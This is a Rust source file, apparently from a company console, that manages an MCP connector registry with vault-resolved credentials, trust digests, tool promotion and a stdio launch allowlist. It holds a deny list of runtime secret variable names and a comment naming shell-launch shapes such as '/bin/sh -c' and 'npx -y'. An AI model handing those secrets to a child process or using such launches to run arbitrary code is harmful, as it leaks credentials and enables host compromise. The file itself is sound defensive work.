//! Connector catalog as rows, and the governed path for adding any MCP server.
//!
//! Three things live here:
//!
//! 1. **The catalog** — `company_mcp_connectors` rows replace the compile-time
//!    `Vec<ConnectorTemplate>` that used to be the whole product surface.
//!    Platform built-ins carry `company_id IS NULL`; a company's own MCP
//!    servers carry its id. [`connector_catalog_rows`] is what
//!    [`super::connectors`] serves.
//!
//! 2. **The add-server flow** — either a streamable-HTTP endpoint or a `stdio`
//!    command to spawn, plus a credential *reference* and the scopes the
//!    operator is willing to grant. stdio is what a local MCP server should
//!    normally be: a child process over pipes, with no listening port to start,
//!    supervise, or leave running. No secret value crosses this boundary:
//!    `credential_ref` and `env_refs` name the child's environment variables;
//!    each value is resolved at connect time from the company credential
//!    vault ([`resolve_credential_reference`]), never from the host process
//!    environment.
//!
//! 3. **Discovery and promotion** — `tools/list` against the registered server
//!    writes `company_mcp_connector_tools` rows that start `unvetted` and
//!    `propose_only`. Nothing an unvetted server advertises becomes runnable
//!    because it was advertised; an operator promotes a tool by name, and that
//!    promotion is a governed mutation with a receipt.
//!
//! Every mutation here owns its admission: authority lock, governed principal,
//! write, receipt, commit. Discovery talks to the network between two
//! transactions — it admits, connects, then re-validates before writing, so an
//! unauthenticated caller can never make this process dial out.

mod launch_policy;

use std::{
    collections::HashMap,
    sync::{Arc, OnceLock},
    time::{Duration, Instant},
};

use axum::{
    extract::{Path, Query, State},
    http::{HeaderMap, StatusCode},
    routing::{delete, get, post},
    Json, Router,
};
use hsm_agent_tools::mcp_config::McpServer;
use hsm_agent_tools::tool_search::DeferredToolEntry;
use serde::{Deserialize, Serialize};
use serde_json::{json, Value};
use sha2::{Digest, Sha256};
use sqlx::types::Json as SqlxJson;
use uuid::Uuid;

use crate::console::ConsoleState;

use super::mcp_discovery::McpToolCaller;
use super::mcp_transport::{connect_http_resolved, connect_stdio};
use super::no_db;
use super::{db_err, verify_company};

/// Default MCP protocol version for registry discovery.
const REGISTRY_MCP_PROTOCOL_VERSION: &str = "2025-06-18";
/// Connect and read budget for one discovery request.
const DISCOVERY_TIMEOUT_SECS: u64 = 20;
/// Tool ceiling for one discovery request.
const DISCOVERY_MAX_TOOLS: usize = 500;
/// The published MCP server directory. Overridable so a company can point at
/// its own registry instead of the public one.
const DIRECTORY_DEFAULT_BASE: &str = "https://registry.modelcontextprotocol.io";
/// Budget for one directory query.
const DIRECTORY_TIMEOUT_SECS: u64 = 15;
/// Results returned for one search.
const DIRECTORY_PAGE_SIZE: usize = 30;

pub(crate) fn router() -> Router<ConsoleState> {
    Router::new()
        .route(
            "/api/company/companies/:company_id/connectors/registry",
            get(list_registry).post(add_registry_connector),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/directory",
            get(search_directory),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/install",
            post(install_from_directory),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/:connector_key",
            delete(delete_registry_connector).patch(patch_registry_connector),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/:connector_key/discover",
            post(discover_registry_tools),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/:connector_key/trust",
            post(trust_registry_connector),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/:connector_key/authenticate",
            post(authenticate_registry_connector),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/:connector_key/connect",
            post(connect_registry_connector),
        )
        .route(
            "/api/company/companies/:company_id/connectors/registry/:connector_key/tools/:tool_name/promote",
            post(promote_registry_tool),
        )
}

#[derive(Debug, Clone, Serialize, sqlx::FromRow)]
pub(crate) struct McpConnectorRow {
    pub id: Uuid,
    pub company_id: Option<Uuid>,
    pub connector_key: String,
    pub label: String,
    pub category: String,
    pub provider_key: String,
    pub auth_mode: String,
    pub native_runtime: String,
    pub trigger_kinds: Vec<String>,
    pub endpoint_url: Option<String>,
    pub credential_ref: Option<String>,
    pub scopes: Vec<String>,
    pub notes: String,
    pub builtin: bool,
    pub status: String,
    pub created_by: String,
    /// `http` = streamable-HTTP endpoint; `stdio` = spawned child over pipes.
    pub transport: String,
    pub command: Option<String>,
    pub args: Vec<String>,
    /// Environment variable NAMES forwarded into a stdio child, never values.
    pub env_refs: Vec<String>,
    /// The MCP revision this server speaks. `None` uses the runtime default.
    pub protocol_version: Option<String>,
    /// Secret-free Executor integration namespace for browser OAuth.
    pub executor_namespace: Option<String>,
    /// Published directory identity and pinned source descriptor.
    pub registry_name: Option<String>,
    pub source_version: Option<String>,
    pub source_digest: Option<String>,
    pub trust_state: String,
    pub auth_state: String,
    pub connection_state: String,
    pub auth_header: Option<String>,
    pub trusted_by: Option<String>,
    pub trusted_at: Option<String>,
    pub connected_at: Option<String>,
    pub last_connection_error: Option<String>,
}

#[derive(Debug, Clone, Serialize, sqlx::FromRow)]
struct McpConnectorToolRow {
    id: Uuid,
    connector_id: Uuid,
    tool_name: String,
    tool_key: String,
    display_name: String,
    description: String,
    governance_state: String,
    effect_class: String,
    promoted_by: Option<String>,
    discovered_at: String,
}

const CONNECTOR_COLUMNS: &str = "id, company_id, connector_key, label, category, provider_key, \
     auth_mode, native_runtime, trigger_kinds, endpoint_url, credential_ref, scopes, notes, \
     builtin, status, created_by, transport, command, args, env_refs, protocol_version, \
     executor_namespace, registry_name, source_version, source_digest, trust_state, auth_state, \
     connection_state, auth_header, trusted_by, trusted_at::text, connected_at::text, \
     last_connection_error";

/// Reads the catalog a company sees: every platform built-in plus its own
/// registered servers.
///
/// # Errors
///
/// Database failures. A missing table is *not* smoothed over here — the caller
/// that still has a compile-time fallback decides what an unmigrated database
/// means for its surface.
pub(crate) async fn connector_catalog_rows(
    pool: &sqlx::PgPool,
    company_id: Uuid,
) -> Result<Vec<McpConnectorRow>, sqlx::Error> {
    Ok(effective_connector_rows(pool, company_id)
        .await?
        .into_iter()
        .filter(|row| row.status == "available")
        .collect())
}

/// Resolve company overrides before applying availability. Callers augmenting
/// built-ins also need the disabled rows, or they could re-add a disabled app.
pub(crate) async fn effective_connector_rows(
    pool: &sqlx::PgPool,
    company_id: Uuid,
) -> Result<Vec<McpConnectorRow>, sqlx::Error> {
    sqlx::query_as::<_, McpConnectorRow>(&format!(
        "SELECT * FROM (SELECT DISTINCT ON (connector_key) {CONNECTOR_COLUMNS}
           FROM company_mcp_connectors
          WHERE (company_id IS NULL OR company_id = $1)
          ORDER BY connector_key, (company_id IS NOT NULL) DESC) effective
          ORDER BY builtin DESC, lower(label)"
    ))
    .bind(company_id)
    .fetch_all(pool)
    .await
}

fn public_connector(row: &McpConnectorRow) -> Value {
    json!({
        "id": row.id,
        "key": row.connector_key,
        "label": row.label,
        "category": row.category,
        "provider_key": row.provider_key,
        "auth_mode": row.auth_mode,
        "native_runtime": row.native_runtime,
        "trigger_kinds": row.trigger_kinds,
        "endpoint_url": row.endpoint_url,
        // A reference is a name, so it is safe to show; it is never a value.
        "credential_ref": row.credential_ref,
        "scopes": row.scopes,
        "notes": row.notes,
        "builtin": row.builtin,
        "status": row.status,
        "created_by": row.created_by,
        "scope": if row.builtin { "platform" } else { "company" },
        "transport": row.transport,
        "command": row.command,
        "args": row.args,
        // Names, not values — safe to show for the same reason credential_ref is.
        "env_refs": row.env_refs,
        "protocol_version": row.protocol_version,
        "executor_namespace": row.executor_namespace,
        "registry_name": row.registry_name,
        "source_version": row.source_version,
        "source_digest": row.source_digest,
        "trust_state": row.trust_state,
        "auth_state": row.auth_state,
        "connection_state": row.connection_state,
        "auth_header": row.auth_header,
        "trusted_by": row.trusted_by,
        "trusted_at": row.trusted_at,
        "connected_at": row.connected_at,
        "last_connection_error": row.last_connection_error.as_deref().map(|message| {
            super::work_package_governance::redact_secret_text(message)
        }),
    })
}

fn public_tool(row: &McpConnectorToolRow) -> Value {
    json!({
        "id": row.id,
        "connector_id": row.connector_id,
        "tool_name": row.tool_name,
        "tool_key": row.tool_key,
        "display_name": row.display_name,
        "description": row.description,
        "governance_state": row.governance_state,
        "effect_class": row.effect_class,
        "promoted_by": row.promoted_by,
        "discovered_at": row.discovered_at,
        "runnable": row.governance_state == "promoted",
    })
}

/// Validates a caller-supplied MCP endpoint.
///
/// Mirrors the Executor endpoint guard: absolute http(s), a real host, and no
/// URL-embedded credentials — a password in a URL is a secret in a place that
/// logs it.
fn validate_registry_endpoint(endpoint: &str) -> Result<(), String> {
    crate::tools::security::validate_endpoint(endpoint, &registry_endpoint_profile()).map(|_| ())
}

fn registry_endpoint_profile() -> crate::tools::security::OutboundTrustProfile {
    let allowed_origins = std::env::var("HSM_MCP_HTTP_ALLOWED_ORIGINS")
        .ok()
        .into_iter()
        .flat_map(|value| {
            value
                .split(',')
                .map(str::trim)
                .filter(|value| !value.is_empty())
                .map(str::to_owned)
                .collect::<Vec<_>>()
        })
        .collect();
    crate::tools::security::OutboundTrustProfile::RegisteredMcp {
        allowed_origins,
        allow_private: std::env::var("HSM_MCP_ALLOW_PRIVATE_ENDPOINTS").as_deref() == Ok("1"),
        allow_insecure_http: std::env::var("HSM_MCP_ALLOW_INSECURE_HTTP").as_deref() == Ok("1"),
    }
}

async fn enforce_registry_endpoint_policy(
    endpoint: &str,
) -> Result<crate::tools::security::VettedEndpoint, String> {
    crate::tools::security::vet_endpoint(endpoint, &registry_endpoint_profile()).await
}

/// One tool as the registry records it, whichever transport produced it.
struct DiscoveredTool {
    name: String,
    title: Option<String>,
    description: String,
    input_schema: Value,
}

#[derive(Clone)]
struct RegistrySession {
    protocol_version: String,
    source_digest: String,
    tools: Vec<DeferredToolEntry>,
    caller: Arc<dyn McpToolCaller>,
}

const REGISTRY_SESSION_MAX_ENTRIES: usize = 64;
const REGISTRY_SESSION_TTL: Duration = Duration::from_secs(15 * 60);
const REGISTRY_SESSION_SWEEP_INTERVAL: Duration = Duration::from_secs(30);

struct CachedRegistrySession {
    session: RegistrySession,
    last_used: Instant,
}

struct RegistrySessionCache {
    entries: HashMap<RegistrySessionKey, CachedRegistrySession>,
    last_sweep: Instant,
}

impl RegistrySessionCache {
    fn new(now: Instant) -> Self {
        Self {
            entries: HashMap::new(),
            last_sweep: now,
        }
    }

    fn sweep_if_due(&mut self, now: Instant) {
        if now.duration_since(self.last_sweep) < REGISTRY_SESSION_SWEEP_INTERVAL {
            return;
        }
        self.entries
            .retain(|_, entry| now.duration_since(entry.last_used) <= REGISTRY_SESSION_TTL);
        self.last_sweep = now;
    }

    fn get(
        &mut self,
        key: RegistrySessionKey,
        source_digest: &str,
        now: Instant,
    ) -> Option<RegistrySession> {
        self.sweep_if_due(now);
        let expired = self
            .entries
            .get(&key)
            .is_some_and(|entry| now.duration_since(entry.last_used) > REGISTRY_SESSION_TTL);
        if expired {
            self.entries.remove(&key);
            return None;
        }
        let entry = self.entries.get_mut(&key)?;
        if entry.session.source_digest != source_digest {
            self.entries.remove(&key);
            return None;
        }
        entry.last_used = now;
        Some(entry.session.clone())
    }

    fn insert(&mut self, key: RegistrySessionKey, session: RegistrySession, now: Instant) {
        self.sweep_if_due(now);
        if self.entries.len() >= REGISTRY_SESSION_MAX_ENTRIES && !self.entries.contains_key(&key) {
            if let Some(oldest_key) = self
                .entries
                .iter()
                .min_by_key(|(_, entry)| entry.last_used)
                .map(|(entry_key, _)| *entry_key)
            {
                self.entries.remove(&oldest_key);
            }
        }
        self.entries.insert(
            key,
            CachedRegistrySession {
                session,
                last_used: now,
            },
        );
    }

    fn remove(&mut self, key: &RegistrySessionKey) {
        self.entries.remove(key);
    }
}

type RegistrySessionKey = (Uuid, Uuid);

fn registry_sessions() -> &'static tokio::sync::Mutex<RegistrySessionCache> {
    static SESSIONS: OnceLock<tokio::sync::Mutex<RegistrySessionCache>> = OnceLock::new();
    SESSIONS.get_or_init(|| tokio::sync::Mutex::new(RegistrySessionCache::new(Instant::now())))
}

async fn cached_registry_session(
    key: RegistrySessionKey,
    source_digest: &str,
) -> Option<RegistrySession> {
    registry_sessions()
        .lock()
        .await
        .get(key, source_digest, Instant::now())
}

async fn cache_registry_session(key: RegistrySessionKey, session: RegistrySession) {
    registry_sessions()
        .lock()
        .await
        .insert(key, session, Instant::now());
}

async fn remove_registry_session(key: &RegistrySessionKey) {
    registry_sessions().lock().await.remove(key);
}

/// The digest a person approves when they trust a connector. `env_refs` name
/// host environment variables the child process receives, so they are part
/// of what is being trusted: a digest that omitted them let a registrant add
/// secrets to a launch the truster never saw. Empty `env_refs` leave the
/// digest unchanged, so connectors without them keep their trusted digest.
fn source_descriptor_digest(
    registry_name: Option<&str>,
    source_version: Option<&str>,
    transport: &str,
    endpoint_url: Option<&str>,
    command: Option<&str>,
    args: &[String],
    env_refs: &[String],
) -> String {
    let mut descriptor = json!({
        "registry_name": registry_name,
        "source_version": source_version,
        "transport": transport,
        "endpoint_url": endpoint_url,
        "command": command,
        "args": args,
    });
    if !env_refs.is_empty() {
        let mut sorted = env_refs.to_vec();
        sorted.sort();
        sorted.dedup();
        descriptor["env_refs"] = json!(sorted);
    }
    let bytes = serde_json::to_vec(&descriptor).expect("JSON descriptor is serializable");
    format!("sha256:{:x}", Sha256::digest(bytes))
}

/// Revisions offered, newest first, to a connector with no pinned version.
/// Each attempt still requires the server to echo that exact revision.
/// `2025-11-25` is the baseline of openai/mcp-extensions servers, which answer
/// an older offer with their own revision and would otherwise never match.
fn protocol_candidates(explicit: Option<&str>) -> Vec<String> {
    if let Some(version) = explicit
        .map(str::trim)
        .filter(|version| !version.is_empty())
    {
        return vec![version.to_owned()];
    }
    vec![
        "2025-11-25".to_owned(),
        REGISTRY_MCP_PROTOCOL_VERSION.to_owned(),
        "2024-11-05".to_owned(),
    ]
}

fn connector_source_digest(connector: &McpConnectorRow) -> Result<&str, String> {
    connector
        .source_digest
        .as_deref()
        .filter(|digest| !digest.is_empty())
        .ok_or_else(|| "connector has no pinned source digest".to_string())
}

async fn connector_config(
    pool: &sqlx::PgPool,
    company_id: Uuid,
    connector: &McpConnectorRow,
) -> Result<McpServer, (StatusCode, Json<Value>)> {
    if connector.trust_state != "trusted" {
        return Err((
            StatusCode::FORBIDDEN,
            Json(json!({
                "error": "connector source is not trusted",
                "reason_code": "mcp_connector_untrusted",
                "source_digest": connector.source_digest,
            })),
        ));
    }
    if !matches!(
        connector.auth_state.as_str(),
        "ready" | "not_required" | "external"
    ) {
        return Err((
            StatusCode::FAILED_DEPENDENCY,
            Json(json!({
                "error": "connector authentication is not ready",
                "reason_code": "mcp_connector_auth_required",
                "auth_state": connector.auth_state,
            })),
        ));
    }

    if connector.transport == "stdio" {
        let command = connector
            .command
            .as_ref()
            .ok_or_else(|| bad_request("stdio connector has no command to spawn"))?;
        validate_stdio_command(command).map_err(|error| bad_request(&error))?;
        validate_stdio_args(&connector.args).map_err(|error| bad_request(&error))?;
        // Rows registered before the allowlist existed are refused here, at
        // the only point a row turns into a process.
        require_stdio_launch_allowed(command, &connector.args)?;
        let mut config = McpServer::stdio(command.clone())
            .args(connector.args.clone())
            .startup_timeout(Duration::from_secs(DISCOVERY_TIMEOUT_SECS))
            .tool_timeout(Duration::from_secs(DISCOVERY_TIMEOUT_SECS));
        for reference in &connector.env_refs {
            validate_env_ref_name(reference).map_err(|error| bad_request(&error))?;
            config = config.env(
                reference.clone(),
                resolve_credential_reference(pool, company_id, reference).await?,
            );
        }
        if let Some(reference) = connector.credential_ref.as_deref() {
            config = config.env(
                reference.to_owned(),
                resolve_credential_reference(pool, company_id, reference).await?,
            );
        }
        return Ok(config);
    }

    let endpoint = connector
        .endpoint_url
        .as_ref()
        .ok_or_else(|| bad_request("connector has no MCP endpoint"))?;
    validate_registry_endpoint(endpoint).map_err(|error| bad_request(&error))?;
    let mut config = McpServer::http(endpoint.clone())
        .startup_timeout(Duration::from_secs(DISCOVERY_TIMEOUT_SECS))
        .tool_timeout(Duration::from_secs(DISCOVERY_TIMEOUT_SECS));
    match connector.auth_mode.as_str() {
        "none" => {}
        "api_key" => {
            let reference = connector
                .credential_ref
                .as_deref()
                .ok_or_else(|| bad_request("api_key connector has no credential reference"))?;
            let header = connector.auth_header.as_deref().unwrap_or("X-API-Key");
            config = config.header(
                header.to_owned(),
                resolve_credential_reference(pool, company_id, reference).await?,
            );
        }
        "bearer" => {
            let reference = connector.credential_ref.as_deref().ok_or_else(|| {
                bad_request("authenticated connector has no credential reference")
            })?;
            config = config
                .bearer_token(resolve_credential_reference(pool, company_id, reference).await?);
        }
        // An operator may still name an environment variable holding the
        // token; otherwise the OAuth grant is not held by this runtime.
        "oauth2" => match connector.credential_ref.as_deref() {
            Some(reference) => {
                config = config
                    .bearer_token(resolve_credential_reference(pool, company_id, reference).await?);
            }
            None => return Err(oauth_grant_outside_runtime_refusal(connector)),
        },
        _ => return Err(bad_request("unsupported connector authentication mode")),
    }
    Ok(config)
}

/// Whether this connector's OAuth grant lives outside this runtime.
///
/// `add_registry_connector` requires `executor_namespace` for `oauth2`, and
/// `authenticate_registry_connector` settles such a row as
/// `auth_state = 'external'` without ever writing `credential_ref`: the browser
/// handoff stores the token in the Executor, whose tools reach Company OS
/// through the Executor bridge sync. The row is authenticated, just not by
/// anything this runtime can present to the MCP endpoint.
fn oauth_grant_outside_runtime(connector: &McpConnectorRow) -> bool {
    connector.auth_mode == "oauth2" && connector.credential_ref.is_none()
}

/// The typed refusal for opening a direct session on such a connector. It
/// reuses the reason code `authenticate_registry_connector` gives an OAuth
/// connector this runtime cannot authenticate itself.
fn oauth_grant_outside_runtime_refusal(connector: &McpConnectorRow) -> (StatusCode, Json<Value>) {
    let error = if connector.executor_namespace.is_some() {
        "OAuth connector is authenticated through the Executor; this runtime holds no token to open a direct MCP session"
    } else {
        "OAuth connector has no Executor namespace"
    };
    (
        StatusCode::NOT_IMPLEMENTED,
        Json(json!({
            "error": error,
            "reason_code": "mcp_oauth_adapter_unavailable",
            "executor_namespace": connector.executor_namespace,
        })),
    )
}

async fn open_registry_session(
    pool: &sqlx::PgPool,
    company_id: Uuid,
    connector: &McpConnectorRow,
) -> Result<RegistrySession, (StatusCode, Json<Value>)> {
    let source_digest = connector_source_digest(connector)
        .map_err(|error| bad_request(&error))?
        .to_owned();
    let key = (company_id, connector.id);
    if let Some(session) = cached_registry_session(key, &source_digest).await {
        return Ok(session);
    }
    let resolution = match connector.endpoint_url.as_deref() {
        Some(endpoint) => Some(
            enforce_registry_endpoint_policy(endpoint)
                .await
                .map_err(|error| bad_request(&error))?,
        ),
        None => None,
    };
    let config = connector_config(pool, company_id, connector).await?;
    let mut failures = Vec::new();
    for version in protocol_candidates(connector.protocol_version.as_deref()) {
        let connected = if connector.transport == "stdio" {
            connect_stdio(&connector.connector_key, &config, &version)
                .await
                .map(|(tools, caller)| (tools, caller as Arc<dyn McpToolCaller>))
        } else {
            let resolution = resolution
                .as_ref()
                .expect("HTTP connector endpoint was resolved before configuration");
            connect_http_resolved(
                &connector.connector_key,
                &config,
                &version,
                &resolution.hostname,
                &resolution.addresses,
            )
            .await
            .map(|(tools, caller)| (tools, caller as Arc<dyn McpToolCaller>))
        };
        match connected {
            Ok((tools, caller)) => {
                let session = RegistrySession {
                    protocol_version: version,
                    source_digest,
                    tools,
                    caller,
                };
                cache_registry_session(key, session.clone()).await;
                return Ok(session);
            }
            Err(error) => failures.push(format!("{version}: {error}")),
        }
    }
    Err((
        StatusCode::BAD_GATEWAY,
        Json(json!({
            "error": "MCP connection failed for every supported protocol revision",
            "attempts": failures,
        })),
    ))
}

/// Resolves a credential *reference* to its value from the company's encrypted
/// credential vault (`company_credentials`), once, at connect time. It never
/// reads the host process environment: a registered MCP server must not be
/// handed a runtime secret by name.
///
/// # Errors
///
/// A reserved runtime name is a refusal; a name with no matching connected
/// company credential is a dependency failure (fail closed, no env fallback).
async fn resolve_credential_reference(
    pool: &sqlx::PgPool,
    company_id: Uuid,
    reference: &str,
) -> Result<String, (StatusCode, Json<Value>)> {
    // Rows registered before the reserved-name rule existed are refused here,
    // at the only point a reference turns into a value.
    if is_reserved_runtime_env(reference) {
        return Err((
            StatusCode::FORBIDDEN,
            Json(json!({
                "error": format!(
                    "credential reference `{reference}` names a runtime credential and is never \
                     resolved for a registered MCP server"
                )
            })),
        ));
    }
    let row: Option<(String, String)> = sqlx::query_as(
        r#"SELECT provider_key, secret_value FROM company_credentials
           WHERE company_id = $1
             AND status = 'connected'
             AND (provider_key = $2 OR env_var = $2)
           ORDER BY (env_var = $2) DESC, lower(provider_key)
           LIMIT 1"#,
    )
    .bind(company_id)
    .bind(reference)
    .fetch_optional(pool)
    .await
    .map_err(|e| {
        (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(json!({ "error": format!("credential lookup failed: {e}") })),
        )
    })?;
    let Some((provider_key, stored)) = row else {
        return Err((
            StatusCode::FAILED_DEPENDENCY,
            Json(json!({
                "error": format!(
                    "credential reference `{reference}` has no connected company credential; \
                     store it in company_credentials, never the host environment"
                )
            })),
        ));
    };
    let context = super::workspace_catalog::company_credential_context(company_id, &provider_key);
    let value = super::workspace_catalog::decrypt_company_secret_stored_for(&context, &stored)
        .map_err(|e| {
            (
                StatusCode::FAILED_DEPENDENCY,
                Json(json!({ "error": format!("credential `{reference}` decrypt failed: {e}") })),
            )
        })?;
    let value = value.trim().to_string();
    if value.is_empty() {
        return Err((
            StatusCode::FAILED_DEPENDENCY,
            Json(json!({
                "error": format!("credential reference `{reference}` resolved to an empty value")
            })),
        ));
    }
    Ok(value)
}

async fn de_trust_registry_connector_tx(
    tx: &mut sqlx::Transaction<'_, sqlx::Postgres>,
    company_id: Uuid,
    connector_id: Uuid,
    actor: &str,
    governance: &Value,
    failure_kind: &str,
    error: &str,
    auth_failed: bool,
) -> Result<(), (StatusCode, Json<Value>)> {
    let safe_error: String = super::work_package_governance::redact_secret_text(error)
        .chars()
        .take(512)
        .collect();
    sqlx::query(
        "UPDATE company_mcp_connectors
            SET trust_state='untrusted', trusted_by=NULL, trusted_at=NULL,
                auth_state=CASE WHEN $4 THEN 'error' ELSE auth_state END,
                connection_state='error', connected_at=NULL,
                last_connection_error=$3, updated_at=now()
          WHERE company_id=$1 AND id=$2",
    )
    .bind(company_id)
    .bind(connector_id)
    .bind(&safe_error)
    .bind(auth_failed)
    .execute(&mut **tx)
    .await
    .map_err(|e| db_err("mcp connector failure", e))?;
    super::tool_catalog::record_governed_receipt_tx(
        tx,
        company_id,
        actor,
        "authored_mcp_connector_de_trusted",
        "mcp_connector",
        &connector_id.to_string(),
        json!({
            "failure_kind": failure_kind,
            "trust_state": "untrusted",
            "auth_state": auth_failed.then_some("error"),
            "connection_state": "error",
            "error": safe_error,
        }),
        governance,
    )
    .await?;
    Ok(())
}

fn normalized_key(raw: &str) -> String {
    raw.trim().to_ascii_lowercase()
}

/// A stdio server is spawned, never shelled out to.
///
/// The command is an executable name or path. Every character that would give
/// a shell something to interpret — a space, a pipe, a redirect, a semicolon,
/// a substitution — is refused here, and `..` cannot appear at all.
fn validate_stdio_command(command: &str) -> Result<(), String> {
    if command.is_empty() || command.len() > 512 {
        return Err("command is empty or too long".to_string());
    }
    if command.contains("..") {
        return Err("command cannot contain a path escape".to_string());
    }
    if !command.bytes().all(|byte| {
        byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'.' | b'/' | b'@' | b'+' | b'-')
    }) {
        return Err("command must be an executable name or path, not a shell line".to_string());
    }
    Ok(())
}

/// Arguments are passed to the child as a vector, so they need no quoting — but
/// control characters would still corrupt the spawn, and an unbounded argv is a
/// denial-of-service shape.
fn validate_stdio_args(args: &[String]) -> Result<(), String> {
    if args.len() > 64 {
        return Err("a stdio server takes at most 64 arguments".to_string());
    }
    let total: usize = args.iter().map(String::len).sum();
    if total > 4096 {
        return Err("stdio arguments are too long".to_string());
    }
    if args.iter().any(|arg| arg.chars().any(char::is_control)) {
        return Err("stdio arguments cannot contain control characters".to_string());
    }
    Ok(())
}

/// The host's permitted stdio launches: a JSON array of exact argv arrays, for
/// example `[["/usr/local/bin/github-mcp-server","stdio"]]`.
///
/// A stdio connector runs a child process as the Company OS user, on the host
/// every company shares. The character rules above cannot make that safe:
/// `/bin/sh -c …`, `node -e …`, and `npx -y <any package>` are plain
/// executables with plain arguments. So a company may launch only a command
/// line the host operator listed, matched argument for argument. Unset, empty,
/// or unparseable permits no stdio launch at all.
const STDIO_ALLOWLIST_ENV: &str = "HSM_MCP_STDIO_ALLOWED";

fn configured_stdio_allowlist() -> Vec<Vec<String>> {
    let Ok(raw) = std::env::var(STDIO_ALLOWLIST_ENV) else {
        return Vec::new();
    };
    launch_policy::parse_stdio_allowlist(&raw).unwrap_or_else(|error| {
        tracing::warn!(
            %error,
            "{STDIO_ALLOWLIST_ENV} is not a JSON array of argv arrays; no stdio MCP launch is permitted"
        );
        Vec::new()
    })
}

fn require_stdio_launch_allowed(
    command: &str,
    args: &[String],
) -> Result<(), (StatusCode, Json<Value>)> {
    if launch_policy::stdio_launch_allowed(command, args, &configured_stdio_allowlist()) {
        return Ok(());
    }
    let launch: Vec<&str> = std::iter::once(command)
        .chain(args.iter().map(String::as_str))
        .collect();
    Err((
        StatusCode::FORBIDDEN,
        Json(json!({
            "error": format!(
                "this host does not permit that stdio MCP launch; the operator must list the \
                 exact command line in {STDIO_ALLOWLIST_ENV}"
            ),
            "reason_code": "mcp_stdio_launch_not_allowlisted",
            "launch": launch,
        })),
    ))
}

/// Variable-name prefixes that carry this runtime's own authority: the
/// credential vault master key and every other `HSM_*` secret, database URLs
/// and libpq settings, and platform cloud credentials. A company-registered MCP
/// server must never receive them; a company names its own variable instead
/// (for example `ACME_CRM_TOKEN`).
const RESERVED_RUNTIME_ENV_PREFIXES: &[&str] = &[
    "HSM_",
    "DATABASE_",
    "PG",
    "POSTGRES",
    "OPENROUTER_",
    "AWS_",
    "SUPABASE_",
];

/// Exact variable names the runtime reads for platform-paid model, tool, and
/// bot access, plus its session-signing secret.
const RESERVED_RUNTIME_ENV_NAMES: &[&str] = &[
    "ANTHROPIC_API_KEY",
    "OPENAI_API_KEY",
    "XAI_API_KEY",
    "GEMINI_API_KEY",
    "GOOGLE_API_KEY",
    "BRAVE_API_KEY",
    "FIRECRAWL_API_KEY",
    "SERPER_API_KEY",
    "BROWSERBASE_API_KEY",
    "BROWSER_USE_API_KEY",
    "CF_API_TOKEN",
    "TELEGRAM_TOKEN",
    "DISCORD_TOKEN",
    "TYPEDB_PASSWORD",
    "JWT_SECRET",
];

fn is_reserved_runtime_env(name: &str) -> bool {
    let upper = name.to_ascii_uppercase();
    RESERVED_RUNTIME_ENV_PREFIXES
        .iter()
        .any(|prefix| upper.starts_with(prefix))
        || RESERVED_RUNTIME_ENV_NAMES.contains(&upper.as_str())
}

/// An environment reference is a variable name. A value would be a secret at
/// rest in a table nothing redacts, and a name reserved for the runtime's own
/// authority would hand that authority to a company-registered child process.
fn validate_env_ref_name(name: &str) -> Result<(), String> {
    if is_reserved_runtime_env(name) {
        return Err(format!(
            "`{name}` is reserved for the Company OS runtime's own credentials and is never \
             passed to a registered MCP server; store the company's secret under its own name"
        ));
    }
    let valid = !name.is_empty()
        && name.len() <= 128
        && name
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || byte == b'_')
        && !name
            .bytes()
            .next()
            .is_some_and(|byte| byte.is_ascii_digit());
    if valid {
        Ok(())
    } else {
        Err(format!(
            "`{name}` is not an environment variable name; env_refs carries names, never values"
        ))
    }
}

fn validate_auth_header(name: &str) -> Result<String, String> {
    let normalized = name.trim().to_ascii_lowercase();
    if normalized.parse::<reqwest::header::HeaderName>().is_err()
        || matches!(
            normalized.as_str(),
            "host"
                | "content-length"
                | "connection"
                | "transfer-encoding"
                | "proxy-authorization"
                | "cookie"
                | "set-cookie"
        )
    {
        return Err("auth_header is invalid or security-sensitive".to_string());
    }
    Ok(name.trim().to_string())
}

fn validate_executor_namespace(namespace: &str) -> Result<String, String> {
    let namespace = namespace.trim();
    if namespace.is_empty()
        || namespace.len() > 128
        || !namespace
            .bytes()
            .all(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'-' | b'.'))
    {
        return Err("executor_namespace contains unsupported characters".to_string());
    }
    Ok(namespace.to_string())
}

/// Derives the catalog tool key for one discovered tool.
///
/// Namespaced by connector so two servers advertising `search` stay distinct,
/// and reduced to the character set the table's check constraint accepts.
fn discovered_tool_key(connector_key: &str, tool_name: &str) -> String {
    let sanitized = tool_name
        .trim()
        .to_ascii_lowercase()
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '_' | '.' | ':' | '-') {
                c
            } else {
                '_'
            }
        })
        .collect::<String>();
    let key = format!("mcp.{connector_key}.{sanitized}");
    key.chars().take(190).collect()
}

#[derive(Debug, Deserialize)]
struct AddConnectorBody {
    connector_key: String,
    label: String,
    /// `http` (default) or `stdio`.
    #[serde(default)]
    transport: Option<String>,
    /// Required for `http`.
    #[serde(default)]
    endpoint_url: Option<String>,
    /// Required for `stdio`: the executable to spawn. Not a shell line.
    #[serde(default)]
    command: Option<String>,
    #[serde(default)]
    args: Option<Vec<String>>,
    /// Environment variable NAMES to forward into a stdio child.
    #[serde(default)]
    env_refs: Option<Vec<String>>,
    /// The MCP revision this server speaks, e.g. `2024-11-05`.
    #[serde(default)]
    protocol_version: Option<String>,
    #[serde(default)]
    category: Option<String>,
    #[serde(default)]
    provider_key: Option<String>,
    #[serde(default)]
    auth_mode: Option<String>,
    /// Header used by `api_key`; defaults to `X-API-Key`.
    #[serde(default)]
    auth_header: Option<String>,
    #[serde(default)]
    credential_ref: Option<String>,
    /// Secret-free namespace used by the Executor browser OAuth adapter.
    #[serde(default)]
    executor_namespace: Option<String>,
    #[serde(default)]
    scopes: Option<Vec<String>>,
    #[serde(default)]
    notes: Option<String>,
}

#[derive(Debug, Deserialize)]
